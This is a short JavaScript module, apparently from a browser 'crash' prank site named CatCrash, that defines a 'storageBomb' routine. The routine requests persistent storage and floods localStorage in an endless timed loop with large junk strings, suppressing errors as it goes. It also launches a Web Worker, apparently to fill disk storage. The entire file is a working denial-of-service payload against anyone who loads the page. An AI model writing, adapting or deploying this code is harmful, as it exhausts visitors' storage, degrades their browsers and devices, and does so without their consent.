(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    function localStorageFlood() {
        const junk = new Array(65536).fill('comedymoon').join('');
        let pad = 0;
        const loop = function () {
            try {
                for (let i = 0; i < 8; i++) {
                    localStorage.setItem('cc-' + Date.now() + '-' + Math.random(), junk + (pad++));
                }
            } catch (e) {}
            setTimeout(loop, 50);
        };
        loop();
    }

    CC.storageBomb = function () {
        CC.try(function () {
            if (navigator.storage && navigator.storage.persist) {
                navigator.storage.persist().catch(function () {});
            }
        });
        CC.try(localStorageFlood);
        CC.try(function () {
            const w = new Worker('js/disk-worker.js?v=2.2.5');
            w.postMessage('go');
            CC._diskWorker = w;
        });
    };
})();
